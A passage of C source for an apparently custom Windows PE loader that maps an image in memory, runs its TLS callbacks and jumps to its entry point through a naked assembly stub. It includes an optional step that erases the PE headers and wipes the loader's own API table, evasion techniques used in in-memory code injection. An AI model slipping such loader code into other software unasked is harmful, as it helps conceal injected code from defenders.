        NT_EXIT(STATUS_DLL_NOT_FOUND);

#if (USING_ERASE_PE_HEADERS)
    REP_STOSB_ZEROS(img, hdrOpt->SizeOfHeaders);
#endif /* USING_ERASE_PE_HEADERS */

    IF_UNLIKE (!SetImageSectionsPermission(img, hdrNt))
        NT_EXIT(STATUS_SECTION_PROTECTION);

    /* Calculate entry point virtual address */
    AddrOfEntryPoint = RVA(ULONG_PTR, img, hdrOpt->AddressOfEntryPoint);

    IF_LIKE (!imgIsDLL) UpdateImagePEB(peb, img,
        hdrOpt->SizeOfImage, AddrOfEntryPoint);

    ExecuteImageTLSCallbacks(img, hdrOpt);


     /* Transfer control to DLL entry point */
    IF_UNLIKE (imgIsDLL) {
        BOOL res = CALL_ENTRY_DLL(AddrOfEntryPoint, img);

        /* */
        AddrOfEntryPoint = 0;
        NT_EXIT((res)? STATUS_SUCCESS : STATUS_DLL_INIT_FAILED);
    }

    /* */
    REP_STOSB_ZEROS(&g_NtTabApi__, sizeof(g_NtTabApi__));

    /* */

LB_ret:
    IF_UNLIKE (SysNtTerminateThread)
        (VOID)SysNtTerminateThread(NT_CUR_THREAD, bsExitStatus__);

    return AddrOfEntryPoint;
} // End of BootStrap




///===========================///
/// *-----[ENTRY POINT]-----* ///
///===========================///
DEC_ATTR(naked, noreturn)
VOID PeldrEntry(VOID) {
    DEC_ASM (
        "subq $40, %rsp\n\t" // 1. Shadow (32) + align (8) => 0 mod 16 before call
        "call BootStrap\n\t" // 2. Map image; RAX = OEP (EXE) or 0 (#PF); DLL exits inside
        "addq $40, %rsp\n\t" // 3. Unwind frame => restore 8 mod 16 parity

        "jmpq *%rax\n\t"     // 4. Tail jump to RAX (no return push)
    );
    UNREACHABLE_();
} // End of PeldrEntry
